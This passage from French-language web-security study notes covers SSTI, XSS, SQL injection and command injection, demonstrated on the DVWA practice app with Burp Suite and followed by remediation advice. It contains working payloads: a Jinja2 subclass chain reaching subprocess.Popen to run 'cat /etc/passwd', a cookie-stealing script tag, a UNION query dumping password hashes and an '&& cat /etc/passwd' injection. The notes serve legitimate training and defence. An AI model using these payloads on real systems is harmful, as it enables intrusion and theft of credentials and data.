# Accéder à la classe de la string vide
{{''.__class__}}
→ <class 'str'>

# Remonter à la classe de base "object"
{{''.__class__.__mro__}}
→ (<class 'str'>, <class 'object'>)

# Lister toutes les sous-classes disponibles
{{''.__class__.__mro__[1].__subclasses__()}}
→ [<class '_frozen_importlib.BuiltinImporter'>, ...]
# Liste énorme, je cherche subprocess.Popen (souvent index ~515)

# Exécuter une commande (index 515 = subprocess.Popen)
{{''.__class__.__mro__[1].__subclasses__()[515]('ls /', shell=True, stdout=-1).communicate()[0]}}

# Lire un fichier sensible
{{''.__class__.__mro__[1].__subclasses__()[515]('cat /etc/passwd', shell=True, stdout=-1).communicate()[0]}}
```

L'index exact de `subprocess.Popen` varie selon l'environnement. En pratique, on écrit un script pour chercher l'index automatiquement.

---

## Comment je corrige SSTI

### Correction principale: ne jamais injecter l'input dans la structure du template

```python
# MAUVAIS: l'input construit le template → SSTI possible
template = f"<h1>Bonjour, {user_input}!</h1>"
return render_template_string(template)

# BON: l'input est une variable du template → Sécurisé
return render_template('index.html', name=user_input)
```

Jinja2 gère l'échappement des variables `{{ }}` automatiquement.

### Correction supplémentaire: valider et nettoyer

```python
import re

def valider_nom(nom):
    # Autoriser seulement lettres, chiffres et espaces
    return re.sub(r'[^a-zA-Z0-9\s]', '', nom)

@app.route('/safe_example')
def safe_example():
    name = valider_nom(request.args.get('name', 'Visiteur'))
    return render_template('index.html', name=name)
```

### Principe du moindre privilège

Même si une SSTI réussit, si l'application tourne avec un utilisateur système restreint (pas root), les dégâts sont limités. L'attaquant ne peut pas lire `/etc/shadow` ou écrire en dehors du dossier de l'application.

---

# 5. Exploiter avec Burp Suite: cas pratiques

## Ce que j'ai fait sur DVWA

### XSS Réfléchi avec Burp Suite

**Contexte**: La page `/vulnerabilities/xss_r/` de DVWA prend un paramètre `name` et l'affiche sans filtrage.

```php
// Code PHP vulnérable (côté serveur)
echo "<pre>Hello " . $_GET['name'] . "</pre>";
```

**Ma démarche**:

1. Je navigue vers la page dans le navigateur Burp
2. Je soumets un nom normal (`test`)
3. Burp intercepte la requête: `GET /vulnerabilities/xss_r/?name=test`
4. J'envoie vers le Repeater
5. Dans le Repeater, je modifie le paramètre:
   ```
   name=<script>alert(document.cookie)</script>
   ```
6. J'envoie et j'analyse la réponse
7. Je clique droit → **Show response in browser**
8. L'alerte s'affiche avec les cookies: `PHPSESSID=kpor322...; security=low`

---

### SQL Injection avec Burp Suite

**Contexte**: La page `/vulnerabilities/sqli/` prend un `user_id` et construit une requête SQL directement.

```php
// Code PHP vulnérable
$id = $_REQUEST['id'];
$query = "SELECT first_name, last_name FROM users WHERE user_id = '$id'";
```

**Ma démarche**:

1. J'intercepte la requête pour `id=1`
2. J'envoie vers le Repeater
3. Je teste le bypass: `id=1' OR '1'='1`
4. La page retourne tous les utilisateurs → SQLi confirmée

**Extraction des hashes de mots de passe**:
```
id=-1' UNION SELECT first_name, password FROM users --
```

La requête complète générée:
```sql
SELECT first_name, last_name FROM users WHERE user_id = '-1'
UNION SELECT first_name, password FROM users --'
```

La réponse affiche les usernames et leurs hashes de mot de passe.

---

### Command Injection avec Burp Suite

**Contexte**: La page `/vulnerabilities/exec/` ping une adresse IP fournie par l'utilisateur. Le code PHP passe l'input directement à `shell_exec()`.

```php
// Code PHP vulnérable
shell_exec('ping ' . $_POST['ip']);
```

**Ma démarche**:

1. J'intercepte la requête pour `ip=127.0.0.1`
2. J'envoie vers le Repeater
3. Je modifie le payload:
   ```
   ip=127.0.0.1 && cat /etc/passwd
   ```
   (Encodé en URL: `127.0.0.1%20%26%26%20cat%20%2Fetc%2Fpasswd`)

La commande exécutée côté serveur:
```bash
ping 127.0.0.1 && cat /etc/passwd
```

`&&` enchaîne deux commandes. La deuxième (`cat /etc/passwd`) s'exécute après le ping, et son contenu s'affiche dans la réponse.

---

## Les séparateurs de commandes à connaître

```bash
;     # Exécuter la deuxième commande dans tous les cas
&&    # Exécuter seulement si la première réussit
||    # Exécuter seulement si la première échoue
|     # Pipe: la sortie de la première est l'entrée de la seconde
`cmd` # Substitution de commande (backticks)
$(cmd)# Substitution de commande (alternative)
```

---

# 6. Récapitulatif défensif

## Tableau des vulnérabilités

| Vulnérabilité | Cause principale | Impact | Correction principale |
|---------------|-----------------|--------|-----------------------|
| **XSS** | Input affiché sans échappement | Vol de cookies, redirection, keylogger | Autoescape Jinja2, CSP header |
| **SQLi** | Input inséré dans requête SQL | Bypass auth, extraction BDD | Requêtes paramétrées |
| **SSTI** | Input intégré dans template | RCE, lecture fichiers serveur | render_template() + variables |
| **Command Injection** | Input passé à shell_exec/os.system | RCE, prise de contrôle serveur | Ne jamais passer l'input à une commande |

## Le principe commun: ne jamais faire confiance aux inputs

Toutes ces vulnérabilités ont la même origine: **une application qui fait confiance à ce que l'utilisateur envoie** et utilise cet input dans un contexte dangereux sans validation ni assainissement.

```
INPUT UTILISATEUR
        ↓
   VALIDATION (est-ce le bon format?)
        ↓
   ASSAINISSEMENT (nettoyage des caractères dangereux)
        ↓
   UTILISATION SÉCURISÉE (paramétré, échappé, isolé)
```

## Mes règles défensives

**Contre XSS**:
- Utiliser `render_template()` avec des fichiers `.html` séparés
- Ne jamais désactiver l'autoescape Jinja2
- Échapper manuellement avec `markupsafe.escape()` si nécessaire
- Ajouter un header Content-Security-Policy

**Contre SQLi**:
- Toujours utiliser des requêtes paramétrées (`?` placeholders)
- Préférer un ORM (SQLAlchemy) pour ne plus écrire de SQL à la main
- Donner à l'utilisateur BDD de l'app seulement les permissions minimales

**Contre SSTI**:
- Ne jamais construire un template avec une f-string contenant un input utilisateur
- Toujours passer les données utilisateur comme variables contextuelles

**Contre Command Injection**:
- Ne jamais passer un input utilisateur à `os.system()`, `subprocess.call()`, ou `shell_exec()`
- Si c'est inévitable: valider strictement (whitelist des valeurs autorisées)
- Utiliser les bibliothèques Python dédiées (socket, paramiko) plutôt que les commandes shell

## Les outils que j'utilise

| Outil | Usage |
|-------|-------|
| **Burp Suite** | Intercepter, modifier, rejouer les requêtes HTTP |
| **DVWA** | Application volontairement vulnérable pour s'entraîner |
| **Browser DevTools** | Inspecter le DOM, voir les cookies, les requêtes réseau |
| **Flask** | Construire mes propres apps vulnérables pour comprendre |


